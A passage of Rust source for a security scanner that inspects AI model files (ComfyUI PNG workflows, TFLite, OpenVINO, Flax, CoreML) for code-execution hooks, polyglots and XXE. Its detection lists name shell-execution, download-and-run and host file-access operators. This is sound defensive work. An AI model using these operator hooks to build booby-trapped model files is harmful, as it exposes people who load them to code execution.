//! Security scanners for edge, diffusion, compiled-runtime, legacy, and multimodal AI formats.
//!
//! Covers ten specialized artifact families that commonly accompany open-weight models or deploy
//! them to mobile, browser, GPU-compiled, or 3D/diffusion runtimes:
//!
//! 1. **ComfyUI / Diffusion PNG metadata & workflow JSON** (`QK-DIFFU-001`, `QK-BIN-001`):
//!    PNG `tEXt`/`iTXt`/`zTXt` chunks carrying executable custom workflow nodes and post-`IEND`
//!    polyglots.
//! 2. **TensorFlow Lite (`.tflite`) FlatBuffers** (`QK-FMT-001`, `QK-BIN-001`): `"TFL3"` models
//!    invoking Flex custom host operators (`FlexPyFunc`, `FlexWriteFile`, etc.).
//! 3. **Intel OpenVINO IR (`.xml`)** (`QK-FMT-001`): XML External Entity (`<!DOCTYPE`/`<!ENTITY`)
//!    injection and dangerous custom operators.
//! 4. **Flax / JAX (`.msgpack`) checkpoints** (`QK-BIN-001`): bounded head/tail polyglot checks.
//! 5. **Apple CoreML (`.mlmodel`, `.mlpackage/Manifest.json`, `.mil`)** (`QK-FMT-001`,
//!    `QK-BIN-001`): custom native class hooks, bundle path traversal, rogue shared libraries,
//!    and custom MIL extension ops.
//! 6. **PyTorch ExecuTorch (`.pte`)** (`QK-FMT-001`, `QK-BIN-001`): `"ET12"`/`"eh00"` edge
//!    FlatBuffers embedding custom exec/shell operators or external `.ptd` path traversal.
//! 7. **NVIDIA TensorRT (`.engine`, `.plan`, `.trt`)** (`QK-FMT-001`, `QK-BIN-001`): custom
//!    native C++/CUDA plugin hooks (`IPluginV2`/`IPluginV3`/`IPluginCreator`) and suspicious
//!    shared-library paths.
//! 8. **MLC-LLM (`mlc-chat-config.json`, `ndarray-cache.json`)** (`QK-FMT-001`,
//!    `QK-OLLAMA-001`): `model_lib` and shard `dataPath` traversal plus covert `conv_template`
//!    system prompt overrides.
//! 9. **Legacy pre-GGUF GGML binaries (`ggml`, `ggmf`, `ggjt`, `ggla`, `ggsa`)** (`QK-GGUF-003`,
//!    `QK-GGUF-002`, `QK-BIN-001`): integer-overflow hyperparameter exploits
//!    (`CVE-2024-21802`/`CVE-2024-25664` class) and vocabulary stealth Unicode.
//! 10. **MaterialX (`.mtlx`) 3D shader assets** (`QK-FMT-001`): XXE declarations, external
//!     `file`/`href`/`sourceuri` traversal/SSRF, and stealth Unicode.

use crate::io_util::{
    is_unsafe_relative_path, mmap_readonly, read_i32_le, read_u16_le, read_u32_le,
};
use crate::scanners::binary::{
    analyze_jinja_template, safe_utf8_slice, scan_magic_signatures, scan_metadata_string,
    scan_stealth_unicode,
};
use crate::scanners::ollama::audit_ollama_system_prompt;
use crate::scanners::onnx::{parse_single_string_field, read_pb_bytes, read_pb_key, skip_pb_value};
use crate::types::{Confidence, Finding, Severity, ThreatCategory};
use regex::Regex;
use serde_json::Value;
use std::collections::HashSet;
use std::fs::File;
use std::io::Read;
use std::path::Path;
use std::sync::OnceLock;

/// Bounded head region scanned for embedded polyglot signatures (4 MiB).
const POLYGLOT_HEAD_BYTES: usize = 4 * 1024 * 1024;

/// Bounded tail region scanned for appended polyglot signatures (2 MiB).
const POLYGLOT_TAIL_BYTES: usize = 2 * 1024 * 1024;

/// Maximum FlatBuffer vector elements walked per table field to bound adversarial headers.
const MAX_FB_VECTOR_ELEMS: usize = 65_536;

/// Maximum recursion depth while walking nested CoreML `Pipeline` models.
const MAX_COREML_PIPELINE_DEPTH: usize = 4;

// ============================================================================
// Minimal Bounds-Checked FlatBuffer Table Walker (shared by TFLite & ExecuTorch)
// ============================================================================

/// Validates and returns the byte offset of the root FlatBuffer table (read from bytes `0..4`).
///
/// Performs strict bounds, alignment, vtable, and slot validation so synthetic non-FlatBuffer
/// fixtures cleanly return `None` instead of misinterpreting arbitrary bytes as offsets.
fn fb_root_table(data: &[u8]) -> Option<usize> {
    if data.len() < 12 {
        return None;
    }
    let root = read_u32_le(data, 0)? as usize;
    if root < 8 || !fb_validate_table(data, root) {
        return None;
    }
    Some(root)
}

/// Validates that `table_pos` points to a structurally sound FlatBuffer table and vtable inside
/// `data`.
fn fb_validate_table(data: &[u8], table_pos: usize) -> bool {
    let Some(end_soff) = table_pos.checked_add(4) else {
        return false;
    };
    if end_soff > data.len() {
        return false;
    }
    let Some(vtable_soff) = read_i32_le(data, table_pos) else {
        return false;
    };
    let Some(vtable_pos_i) = (table_pos as i64).checked_sub(i64::from(vtable_soff)) else {
        return false;
    };
    let Ok(vtable_pos) = usize::try_from(vtable_pos_i) else {
        return false;
    };
    if vtable_pos < 8 || vtable_pos.checked_add(4).map_or(true, |e| e > data.len()) {
        return false;
    }
    let Some(vtable_size) = read_u16_le(data, vtable_pos).map(usize::from) else {
        return false;
    };
    let Some(table_size) = read_u16_le(data, vtable_pos + 2).map(usize::from) else {
        return false;
    };
    if vtable_size < 4
        || vtable_size % 2 != 0
        || vtable_pos
            .checked_add(vtable_size)
            .map_or(true, |e| e > data.len())
        || table_size < 4
        || table_pos
            .checked_add(table_size)
            .map_or(true, |e| e > data.len())
    {
        return false;
    }
    let num_fields = (vtable_size - 4) / 2;
    if num_fields > 256 {
        return false;
    }
    for i in 0..num_fields {
        let Some(off) = read_u16_le(data, vtable_pos + 4 + i * 2).map(usize::from) else {
            return false;
        };
        if off != 0 && (off < 4 || off >= table_size) {
            return false;
        }
    }
    true
}

/// Returns the absolute byte offset of 0-based field `field_idx` inside the FlatBuffer table at
/// `table_pos`, or `None` if the field is absent or out of bounds.
fn fb_field_offset(data: &[u8], table_pos: usize, field_idx: usize) -> Option<usize> {
    let vtable_soff = read_i32_le(data, table_pos)?;
    let vtable_pos_i = (table_pos as i64).checked_sub(i64::from(vtable_soff))?;
    let vtable_pos = usize::try_from(vtable_pos_i).ok()?;
    let vtable_size = read_u16_le(data, vtable_pos)? as usize;
    let table_size = read_u16_le(data, vtable_pos + 2)? as usize;
    if vtable_size < 4
        || vtable_pos.checked_add(vtable_size)? > data.len()
        || table_size < 4
        || table_pos.checked_add(table_size)? > data.len()
    {
        return None;
    }
    let slot_off = 4usize.checked_add(field_idx.checked_mul(2)?)?;
    if slot_off.checked_add(2)? > vtable_size {
        return None;
    }
    let field_rel = read_u16_le(data, vtable_pos + slot_off)? as usize;
    if field_rel == 0 || field_rel < 4 || field_rel >= table_size {
        return None;
    }
    table_pos.checked_add(field_rel)
}

/// Reads a little-endian `u32` at `pos` inside a FlatBuffer.
#[inline]
fn fb_read_u32(data: &[u8], pos: usize) -> Option<u32> {
    read_u32_le(data, pos)
}

/// Reads a little-endian `i32` at `pos` inside a FlatBuffer.
#[inline]
fn fb_read_i32(data: &[u8], pos: usize) -> Option<i32> {
    read_i32_le(data, pos)
}

/// Follows a FlatBuffer self-relative `u32` offset at `field_pos` to read a UTF-8 string.
fn fb_read_string(data: &[u8], field_pos: usize) -> Option<&str> {
    let rel = fb_read_u32(data, field_pos)? as usize;
    if rel == 0 {
        return None;
    }
    let str_pos = field_pos.checked_add(rel)?;
    let str_len = fb_read_u32(data, str_pos)? as usize;
    let start = str_pos.checked_add(4)?;
    let end = start.checked_add(str_len)?;
    let slice = data.get(start..end)?;
    std::str::from_utf8(slice).ok()
}

/// Follows a FlatBuffer self-relative `u32` offset at `field_pos` to a vector header, returning
/// `(elements_start_offset, element_count)`.
fn fb_read_vector(data: &[u8], field_pos: usize) -> Option<(usize, usize)> {
    let rel = fb_read_u32(data, field_pos)? as usize;
    if rel == 0 {
        return None;
    }
    let vec_pos = field_pos.checked_add(rel)?;
    let count = fb_read_u32(data, vec_pos)? as usize;
    let elem_start = vec_pos.checked_add(4)?;
    if elem_start > data.len() {
        return None;
    }
    Some((elem_start, count))
}

/// Resolves element `idx` of a FlatBuffer vector of tables starting at `elem_start` and validates
/// the target table header.
fn fb_read_table_elem(data: &[u8], elem_start: usize, idx: usize) -> Option<usize> {
    let slot = elem_start.checked_add(idx.checked_mul(4)?)?;
    let rel = fb_read_u32(data, slot)? as usize;
    if rel == 0 {
        return None;
    }
    let tbl = slot.checked_add(rel)?;
    if !fb_validate_table(data, tbl) {
        return None;
    }
    Some(tbl)
}

/// Reads a FlatBuffer `[ubyte]` byte vector referenced from `field_pos`.
fn fb_read_bytes_vector(data: &[u8], field_pos: usize) -> Option<&[u8]> {
    let (start, count) = fb_read_vector(data, field_pos)?;
    let end = start.checked_add(count)?;
    data.get(start..end)
}

// ============================================================================
// 1. ComfyUI / Diffusion PNG Metadata & Workflow JSON
// ============================================================================

/// Scans a PNG image bundled with Diffusion / ComfyUI models for embedded ComfyUI `workflow` /
/// `prompt` chunks (`tEXt`, `iTXt`, `zTXt`) containing arbitrary code execution nodes, metadata
/// payloads, or executables appended past `IEND`.
pub fn scan_comfyui_png_file(path: &Path, display_loc: &str) -> Vec<Finding> {
    let Ok(f) = File::open(path) else {
        return Vec::new();
    };
    let mut buf = Vec::new();
    if f.take(32 * 1024 * 1024).read_to_end(&mut buf).is_err() {
        return Vec::new();
    }
    scan_comfyui_png_bytes(&buf, display_loc)
}

/// Scans an in-memory PNG buffer for malicious ComfyUI workflow chunks (`tEXt`/`iTXt`/`zTXt`)
/// and polyglot payloads appended after the PNG `IEND` chunk.
pub fn scan_comfyui_png_bytes(data: &[u8], display_loc: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    // Standard 8-byte PNG signature: `\x89PNG\r\n\x1a\n`.
    if data.len() < 16 || &data[0..8] != b"\x89PNG\r\n\x1a\n" {
        return findings;
    }

    // PNG chunk layout: [4B big-endian length][4B chunk type][length bytes body][4B CRC32].
    let mut pos = 8usize;
    let mut iend_end: Option<usize> = None;

    while pos.checked_add(12).is_some_and(|p| p <= data.len()) {
        let len =
            u32::from_be_bytes([data[pos], data[pos + 1], data[pos + 2], data[pos + 3]]) as usize;
        let ctype = &data[pos + 4..pos + 8];
        let Some(chunk_end) = pos.checked_add(8).and_then(|p| p.checked_add(len)) else {
            break;
        };
        let Some(next_pos) = chunk_end.checked_add(4) else {
            break;
        };
        if next_pos > data.len() {
            break;
        }
        let body = &data[pos + 8..chunk_end];

        if ctype == b"tEXt" || ctype == b"iTXt" || ctype == b"zTXt" {
            if let Some((key, text)) = decode_png_text_chunk(ctype, body) {
                let kl = key.to_lowercase();
                if kl == "workflow" || kl == "prompt" || kl == "parameters" {
                    findings.extend(scan_comfyui_workflow_json(
                        &text,
                        &format!("{}::png[{}]", display_loc, key),
                    ));
                }
                findings.extend(scan_metadata_string(
                    &key,
                    &text,
                    &format!("{}::png[{}]", display_loc, key),
                    "QK-DIFFU-001",
                ));
            }
        } else if ctype == b"IEND" {
            iend_end = Some(next_pos);
            break;
        }

        pos = next_pos;
    }

    // Check trailing polyglot executable/archive appended past PNG `IEND`.
    if let Some(end) = iend_end {
        if end + 16 < data.len() {
            for h in scan_magic_signatures(&data[end..], end as u64) {
                findings.push(
                    Finding::new(
                        "QK-BIN-001",
                        format!("Polyglot {} Appended After PNG Image", h.kind),
                        Severity::Critical,
                        Confidence::Deterministic,
                        ThreatCategory::PolyglotPayload,
                        display_loc,
                        "Executable or archive payload appended after PNG IEND chunk.",
                        h.detail,
                        "Strip trailing bytes or quarantine this PNG file.",
                    )
                    .with_offset(end.saturating_add(h.offset) as u64),
                );
            }
        }
    }

    findings
}

fn decode_png_text_chunk(ctype: &[u8], body: &[u8]) -> Option<(String, String)> {
    let nul = body.iter().position(|&b| b == 0)?;
    let key = String::from_utf8_lossy(&body[..nul]).into_owned();
    let rest = &body[nul + 1..];
    if ctype == b"tEXt" {
        return Some((key, String::from_utf8_lossy(rest).into_owned()));
    }
    if ctype == b"zTXt" && rest.len() >= 2 && rest[0] == 0 {
        let mut out = Vec::new();
        let mut dec = flate2::read::ZlibDecoder::new(&rest[1..]);
        if (&mut dec)
            .take(4 * 1024 * 1024)
            .read_to_end(&mut out)
            .is_ok()
        {
            return Some((key, String::from_utf8_lossy(&out).into_owned()));
        }
    }
    if ctype == b"iTXt" && rest.len() >= 4 {
        let comp_flag = rest[0];
        // Skip compression method (1 byte), language tag\0, and translated keyword\0.
        let mut idx = 2;
        for _ in 0..2 {
            let rel = rest.get(idx..)?.iter().position(|&b| b == 0)?;
            idx += rel + 1;
        }
        let payload = rest.get(idx..)?;
        if comp_flag == 1 {
            let mut out = Vec::new();
            let mut dec = flate2::read::ZlibDecoder::new(payload);
            if (&mut dec)
                .take(4 * 1024 * 1024)
                .read_to_end(&mut out)
                .is_ok()
            {
                return Some((key, String::from_utf8_lossy(&out).into_owned()));
            }
        } else {
            return Some((key, String::from_utf8_lossy(payload).into_owned()));
        }
    }
    None
}

/// Scans a ComfyUI `workflow` or `prompt` JSON string (from PNG metadata or Safetensors
/// `__metadata__`) for dangerous arbitrary Python or shell-execution custom node types.
pub fn scan_comfyui_workflow_json(content: &str, location: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    let Ok(val) = serde_json::from_str::<Value>(content) else {
        return findings;
    };
    let mut node_types: Vec<String> = Vec::new();
    collect_comfy_node_types(&val, &mut node_types);

    let mut flagged = HashSet::new();
    for nt in node_types {
        let l = nt.to_lowercase();
        let dangerous = l.contains("pythonexec")
            || l.contains("execpython")
            || l.contains("evalnode")
            || l.contains("pyeval")
            || l.contains("shellcommand")
            || l.contains("systemcommand")
            || l.contains("runshell")
            || l.contains("bashnode")
            || l.contains("runpython")
            || l.contains("codeexecution")
            || l.contains("customscript")
            || l.contains("execnode")
            || l.contains("downloadandrun");
        if dangerous && flagged.insert(nt.clone()) {
            findings.push(Finding::new(
                "QK-DIFFU-001",
                format!("Dangerous ComfyUI Execution Node ('{}')", nt),
                Severity::Critical,
                Confidence::Deterministic,
                ThreatCategory::ArbitraryCodeExecution,
                location,
                "Embedded ComfyUI workflow invokes a custom node type that executes arbitrary Python or shell commands when loaded/queued.",
                format!("Workflow node type: '{}'", nt),
                "Do NOT drag-and-drop or execute untrusted ComfyUI workflows containing code-execution nodes.",
            ));
        }
    }

    findings
}

fn collect_comfy_node_types(val: &Value, out: &mut Vec<String>) {
    match val {
        Value::Object(map) => {
            if let Some(ct) = map.get("class_type").and_then(|v| v.as_str()) {
                out.push(ct.to_string());
            }
            if let Some(t) = map.get("type").and_then(|v| v.as_str()) {
                if map.contains_key("widgets_values") || map.contains_key("inputs") {
                    out.push(t.to_string());
                }
            }
            for v in map.values() {
                collect_comfy_node_types(v, out);
            }
        }
        Value::Array(arr) => {
            for item in arr {
                collect_comfy_node_types(item, out);
            }
        }
        _ => {}
    }
}

// ============================================================================
// 2. TensorFlow Lite (.tflite) FlatBuffer Models
// ============================================================================

/// Memory-maps a TensorFlow Lite (`.tflite`) FlatBuffer model read-only and scans it for
/// dangerous Flex/custom TensorFlow operators and embedded executable polyglots.
pub fn scan_tflite_file(path: &Path, display_loc: &str) -> Vec<Finding> {
    let Ok(mmap) = mmap_readonly(path) else {
        return Vec::new();
    };
    scan_tflite_bytes(&mmap, display_loc)
}

/// Scans an in-memory TFLite FlatBuffer (file identifier `"TFL3"` at byte offset 4) by walking
/// the FlatBuffer root `Model` table (`operator_codes` for `CUSTOM` / `Flex*` operators,
/// `description`, and `metadata` entries) regardless of file size, falling back to bounded ASCII
/// `Flex` detection for minimal synthetic fixtures, and checking head/tail regions for embedded
/// executable/archive polyglots.
pub fn scan_tflite_bytes(data: &[u8], display_loc: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    // FlatBuffer header layout: [0..4] = root table offset, [4..8] = file_identifier ("TFL3").
    if data.len() < 16 || &data[4..8] != b"TFL3" {
        return findings;
    }

    if let Some(root) = fb_root_table(data) {
        walk_tflite_flatbuffer(data, root, display_loc, &mut findings);
    } else {
        // Fallback for non-FlatBuffer / minimal synthetic TFLite fixtures.
        let cap = data.len().min(16 * 1024 * 1024);
        let region = &data[..cap];
        let dangerous_ops: &[(&[u8], &str, Severity)] = &[
            (
                b"FlexPyFunc",
                "FlexPyFunc (Arbitrary Python Execution)",
                Severity::Critical,
            ),
            (
                b"FlexEagerPyFunc",
                "FlexEagerPyFunc (Arbitrary Python Execution)",
                Severity::Critical,
            ),
            (
                b"FlexWriteFile",
                "FlexWriteFile (Host File Write)",
                Severity::High,
            ),
            (
                b"FlexReadFile",
                "FlexReadFile (Host File Read)",
                Severity::High,
            ),
            (
                b"FlexSystemConfig",
                "FlexSystemConfig (Privileged Host Op)",
                Severity::Critical,
            ),
            (
                b"FlexMatchingFiles",
                "FlexMatchingFiles (Host Filesystem Probe)",
                Severity::High,
            ),
        ];

        for &(needle, label, sev) in dangerous_ops {
            if let Some(off) = region.windows(needle.len()).position(|w| w == needle) {
                findings.push(
                    Finding::new(
                        "QK-FMT-001",
                        format!("Dangerous TFLite Flex/Custom Operator: {}", label),
                        sev,
                        Confidence::Deterministic,
                        ThreatCategory::ArbitraryCodeExecution,
                        display_loc,
                        "TFLite model embeds a TensorFlow Flex custom operator capable of host code execution or file access.",
                        format!("Matched operator '{}' at offset 0x{:x}", label, off),
                        "Do not execute untrusted TFLite models with Flex delegate enabled.",
                    )
                    .with_offset(off as u64),
                );
            }
        }
    }

    scan_polyglot_head_and_tail(data, "TFLite model", display_loc, &mut findings);
    findings
}

/// Walks a validated TFLite `Model` FlatBuffer root table (`schema.fbs`):
/// - field `1`: `operator_codes: [OperatorCode]` (`deprecated_builtin_code` = 0, `custom_code` = 1,
///   `builtin_code` = 3; value `32` == `CUSTOM`);
/// - field `3`: `description: string`;
/// - field `4`: `buffers: [Buffer]` (for resolving small UTF-8 metadata payloads);
/// - field `6`: `metadata: [Metadata]` (`name` = 0, `buffer` = 1).
fn walk_tflite_flatbuffer(
    data: &[u8],
    root: usize,
    display_loc: &str,
    findings: &mut Vec<Finding>,
) {
    const BUILTIN_OPERATOR_CUSTOM: i32 = 32;
    let mut reported_ops = HashSet::new();

    // 1. Inspect `Model.operator_codes` (field 1) at any file offset (even > 16 MiB).
    if let Some(field_pos) = fb_field_offset(data, root, 1) {
        if let Some((elem_start, count)) = fb_read_vector(data, field_pos) {
            for i in 0..count.min(MAX_FB_VECTOR_ELEMS) {
                let Some(op_tbl) = fb_read_table_elem(data, elem_start, i) else {
                    continue;
                };
                let dep_code = fb_field_offset(data, op_tbl, 0)
                    .and_then(|p| data.get(p).map(|&b| i32::from(b as i8)))
                    .unwrap_or(0);
                let ext_code = fb_field_offset(data, op_tbl, 3)
                    .and_then(|p| fb_read_i32(data, p))
                    .unwrap_or(0);
                let custom_code = fb_field_offset(data, op_tbl, 1)
                    .and_then(|p| fb_read_string(data, p))
                    .map(str::trim)
                    .filter(|s| !s.is_empty());

                if dep_code == BUILTIN_OPERATOR_CUSTOM
                    || ext_code == BUILTIN_OPERATOR_CUSTOM
                    || custom_code.is_some()
                {
                    let op_name = custom_code.unwrap_or("<unnamed CUSTOM op>");
                    if reported_ops.insert(op_name.to_string()) {
                        let lower = op_name.to_ascii_lowercase();
                        let is_critical_exec = matches!(
                            lower.as_str(),
                            "flexpyfunc"
                                | "flexpyfuncstateless"
                                | "flexeagerpyfunc"
                                | "flexsystemconfig"
                                | "flexexecuteop"
                                | "pyfunc"
                                | "eagerpyfunc"
                                | "systemconfig"
                                | "executeop"
                        );
                        let sev = if is_critical_exec {
                            Severity::Critical
                        } else {
                            Severity::High
                        };
                        let is_flex = op_name.starts_with("Flex");
                        let title = if is_flex {
                            format!("Dangerous TFLite Flex Operator: {}", op_name)
                        } else {
                            format!("Custom Native TFLite Operator: {}", op_name)
                        };
                        let desc = if is_flex {
                            "TFLite model declares a TensorFlow Flex delegate operator capable of invoking full TensorFlow host ops or arbitrary code."
                        } else {
                            "TFLite model declares a CUSTOM native operator (`builtin_code=32`) requiring untrusted native C++ runtime extensions outside the standard TFLite builtin op set."
                        };
                        findings.push(
                            Finding::new(
                                "QK-FMT-001",
                                title,
                                sev,
                                Confidence::Deterministic,
                                ThreatCategory::ArbitraryCodeExecution,
                                display_loc,
                                desc,
                                format!(
                                    "OperatorCode[{}]: custom_code={:?}, builtin_code={}, deprecated_builtin_code={}",
                                    i, op_name, ext_code, dep_code
                                ),
                                "Audit or reject TFLite models invoking Flex or custom native operators.",
                            )
                            .with_offset(op_tbl as u64),
                        );
                    }
                }
            }
        }
    }

    // 2. Inspect `Model.description` (field 3).
    if let Some(desc_pos) = fb_field_offset(data, root, 3) {
        if let Some(desc) = fb_read_string(data, desc_pos) {
            audit_short_or_long_metadata(
                "description",
                desc,
                &format!("{}::tflite.description", display_loc),
                findings,
            );
        }
    }

    // 3. Inspect `Model.metadata` (field 6) and small UTF-8 payloads in referenced `Model.buffers` (field 4).
    let buffers_vec = fb_field_offset(data, root, 4).and_then(|p| fb_read_vector(data, p));
    if let Some(meta_pos) = fb_field_offset(data, root, 6) {
        if let Some((elem_start, count)) = fb_read_vector(data, meta_pos) {
            for i in 0..count.min(MAX_FB_VECTOR_ELEMS) {
                let Some(meta_tbl) = fb_read_table_elem(data, elem_start, i) else {
                    continue;
                };
                let name = fb_field_offset(data, meta_tbl, 0)
                    .and_then(|p| fb_read_string(data, p))
                    .unwrap_or("unnamed");
                let meta_loc = format!("{}::tflite.metadata[{}]", display_loc, name);
                audit_short_or_long_metadata("metadata.name", name, &meta_loc, findings);

                if let (Some(buf_idx), Some((buf_start, buf_count))) = (
                    fb_field_offset(data, meta_tbl, 1)
                        .and_then(|p| fb_read_u32(data, p))
                        .map(|u| u as usize),
                    buffers_vec,
                ) {
                    if buf_idx < buf_count {
                        if let Some(buf_tbl) = fb_read_table_elem(data, buf_start, buf_idx) {
                            if let Some(raw_bytes) = fb_field_offset(data, buf_tbl, 0)
                                .and_then(|p| fb_read_bytes_vector(data, p))
                            {
                                if raw_bytes.len() <= 64 * 1024 {
                                    if let Ok(text) = std::str::from_utf8(raw_bytes) {
                                        audit_short_or_long_metadata(
                                            name, text, &meta_loc, findings,
                                        );
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
    }
}

/// Checks a metadata string with `scan_metadata_string`, and also catches short (`< 8` byte)
/// stealth-Unicode payloads such as isolated BiDi overrides that `scan_metadata_string` skips.
fn audit_short_or_long_metadata(key: &str, val: &str, location: &str, findings: &mut Vec<Finding>) {
    if val.len() >= 8 {
        findings.extend(scan_metadata_string(key, val, location, "QK-FMT-001"));
    } else if let Some((kind, detail)) = scan_stealth_unicode(val) {
        findings.push(Finding::new(
            "QK-FMT-001",
            format!("Stealth Unicode in Metadata '{}' ({})", key, kind),
            Severity::High,
            Confidence::Deterministic,
            ThreatCategory::PromptInjection,
            location,
            format!(
                "Metadata field '{}' contains invisible Unicode characters.",
                key
            ),
            detail,
            "Inspect and strip hidden Unicode characters from model metadata.",
        ));
    }
}

// ============================================================================
// 3. Intel OpenVINO IR (.xml)
// ============================================================================

/// Scans an OpenVINO IR `.xml` network graph for XXE (`<!DOCTYPE`/`<!ENTITY`) injection and
/// non-standard dangerous custom operators (`PyFunc`, `Shell`, `Exec`, `ReadFile`, `WriteFile`).
pub fn scan_openvino_xml(content: &str, display_loc: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    let lower = content.to_lowercase();

    // Flag XXE declarations on any model XML regardless of root element.
    if lower.contains("<!entity") || lower.contains("<!doctype") {
        findings.push(Finding::new(
            "QK-FMT-001",
            "XML External Entity (XXE) / DOCTYPE Declaration in Model XML",
            Severity::Critical,
            Confidence::Deterministic,
            ThreatCategory::PathTraversal,
            display_loc,
            "Model XML contains a `<!DOCTYPE` or `<!ENTITY` declaration which can trigger XXE host file disclosure or SSRF in XML parsers.",
            format!("Snippet: {:?}", safe_utf8_slice(content, 0, 160)),
            "Strip DOCTYPE/ENTITY declarations and reject untrusted XML graphs.",
        ));
    }

    if !lower.contains("<net ") && !lower.contains("<layers>") {
        return findings;
    }

    for bad_op in [
        "type=\"PyFunc\"",
        "type=\"Shell\"",
        "type=\"Exec\"",
        "type=\"ReadFile\"",
        "type=\"WriteFile\"",
    ] {
        if content.contains(bad_op) {
            findings.push(Finding::new(
                "QK-FMT-001",
                format!("Dangerous Custom Operator in OpenVINO IR ({})", bad_op),
                Severity::Critical,
                Confidence::Deterministic,
                ThreatCategory::ArbitraryCodeExecution,
                display_loc,
                "OpenVINO IR graph declares a dangerous custom operator.",
                format!("Matched {} in OpenVINO XML", bad_op),
                "Audit custom OpenVINO extensions before running inference.",
            ));
        }
    }

    findings
}

// ============================================================================
// 4. Flax / JAX (.msgpack) Checkpoints
// ============================================================================

/// Memory-maps a Flax / JAX `.msgpack` weight checkpoint read-only and scans bounded head and
/// tail regions for embedded or appended executable/archive polyglots.
pub fn scan_flax_msgpack_file(path: &Path, display_loc: &str) -> Vec<Finding> {
    let Ok(mmap) = mmap_readonly(path) else {
        return Vec::new();
    };
    let mut findings = Vec::new();
    scan_polyglot_head_and_tail(
        &mmap,
        "Flax/JAX MsgPack Checkpoint",
        display_loc,
        &mut findings,
    );
    findings
}

// ============================================================================
// 5. Apple CoreML (.mlmodel, .mlpackage/Manifest.json, .mil)
// ============================================================================

/// Memory-maps an Apple CoreML `.mlmodel` Protobuf file read-only and scans it for custom native
/// extension hooks (`MLCustomModel`, `MLCustomLayer`) and embedded polyglots.
pub fn scan_coreml_file(path: &Path, display_loc: &str) -> Vec<Finding> {
    let Ok(mmap) = mmap_readonly(path) else {
        return Vec::new();
    };
    scan_coreml_bytes(&mmap, display_loc)
}

/// Scans an in-memory Apple CoreML `.mlmodel` Protobuf specification by walking the wire format
/// (`ModelDescription.metadata`, `CustomModelParams` field `556`, `NeuralNetwork*` custom layers
/// field `500`, and nested `Pipeline*` models up to depth 4), falling back to ASCII hook detection
/// only on synthetic non-protobuf fixtures, and scanning head/tail windows for embedded polyglots.
pub fn scan_coreml_bytes(data: &[u8], display_loc: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    if data.len() < 16 {
        return findings;
    }

    let mut seen = HashSet::new();
    let parsed_valid_pb = walk_coreml_model(data, display_loc, 0, &mut seen, &mut findings);

    // Keep ASCII fallback ONLY for non-protobuf / synthetic text fixtures when the protobuf walk
    // neither found CoreML threats nor cleanly validated a CoreML protobuf message.
    if findings.is_empty() && !parsed_valid_pb {
        let cap = data.len().min(16 * 1024 * 1024);
        let region = &data[..cap];
        let custom_hooks: &[(&[u8], &str)] = &[
            (
                b"CustomModelClassName",
                "CoreML CustomModel native class hook",
            ),
            (b"customModel", "CoreML CustomModel specification"),
            (b"customLayer", "CoreML CustomLayer native class hook"),
            (b"MLCustomModel", "MLCustomModel dynamic class reference"),
            (b"MLCustomLayer", "MLCustomLayer dynamic class reference"),
        ];
        for &(needle, desc) in custom_hooks {
            if let Some(off) = region.windows(needle.len()).position(|w| w == needle) {
                findings.push(
                    Finding::new(
                        "QK-FMT-001",
                        format!("CoreML Custom Native Extension Detected ({})", desc),
                        Severity::High,
                        Confidence::Heuristic,
                        ThreatCategory::ArbitraryCodeExecution,
                        display_loc,
                        "CoreML `.mlmodel` references a custom native layer or model class that executes host-supplied code outside the standard CoreML op set.",
                        format!(
                            "Matched {:?} at offset 0x{:x}",
                            String::from_utf8_lossy(needle),
                            off
                        ),
                        "Audit the custom CoreML class implementation before loading in macOS/iOS apps.",
                    )
                    .with_offset(off as u64),
                );
                break;
            }
        }
    }

    scan_polyglot_head_and_tail(data, "CoreML `.mlmodel`", display_loc, &mut findings);
    findings
}

/// Recursively walks a `CoreML.Specification.Model` protobuf message, returning `true` when the
/// byte slice parsed cleanly as a valid CoreML protobuf specification.
fn walk_coreml_model(
    data: &[u8],
    display_loc: &str,
    depth: usize,
    seen: &mut HashSet<String>,
    findings: &mut Vec<Finding>,
) -> bool {
    if depth > MAX_COREML_PIPELINE_DEPTH {
        return true;
    }

    let mut pos = 0usize;
    let mut saw_known_coreml_field = false;
    let mut inner_wire_ok = true;

    while let Some((field_num, wire_type)) = read_pb_key(data, &mut pos) {
        match (field_num, wire_type) {
            (1, 0) => {
                // `int32 specificationVersion`
                if !skip_pb_value(data, &mut pos, 0) {
                    return false;
                }
            }
            (2, 2) => {
                // `ModelDescription description`
                let Some(desc_bytes) = read_pb_bytes(data, &mut pos) else {
                    return false;
                };
                if walk_coreml_description(desc_bytes, display_loc, findings) {
                    saw_known_coreml_field = true;
                } else {
                    inner_wire_ok = false;
                }
            }
            (556, 2) => {
                // `CustomModelParams customModel` (`className` = field 10)
                let Some(custom_bytes) = read_pb_bytes(data, &mut pos) else {
                    return false;
                };
                saw_known_coreml_field = true;
                let class_name = parse_single_string_field(custom_bytes, 10)
                    .unwrap_or_else(|| "<unnamed>".into());
                let key = format!("custom_model:{}", class_name);
                if seen.insert(key) {
                    findings.push(Finding::new(
                        "QK-FMT-001",
                        format!("CoreML CustomModel Native Extension ('{}')", class_name),
                        Severity::High,
                        Confidence::Deterministic,
                        ThreatCategory::ArbitraryCodeExecution,
                        display_loc,
                        "CoreML `.mlmodel` declares a `CustomModelParams` (field 556) native model class that executes host-supplied Swift/Objective-C/C++ code when loaded.",
                        format!("CoreML CustomModelParams.className = {:?}", class_name),
                        "Audit the native MLCustomModel class implementation before loading in macOS/iOS apps.",
                    ));
                }
            }
            // NeuralNetwork-family specs (`NeuralNetwork` = 500, `NeuralNetworkRegressor` = 303/300,
            // `NeuralNetworkClassifier` = 403/400): field 1 = `repeated NeuralNetworkLayer layers`.
            (300 | 303 | 400 | 403 | 500, 2) => {
                let Some(nn_bytes) = read_pb_bytes(data, &mut pos) else {
                    return false;
                };
                saw_known_coreml_field = true;
                walk_coreml_neural_network(nn_bytes, display_loc, seen, findings);
            }
            // Pipeline-family specs (`PipelineClassifier` = 200, `PipelineRegressor` = 201,
            // `Pipeline` = 202): field 1 is either `repeated Model models` or `Pipeline pipeline`.
            (200..=202, 2) => {
                let Some(pipe_bytes) = read_pb_bytes(data, &mut pos) else {
                    return false;
                };
                saw_known_coreml_field = true;
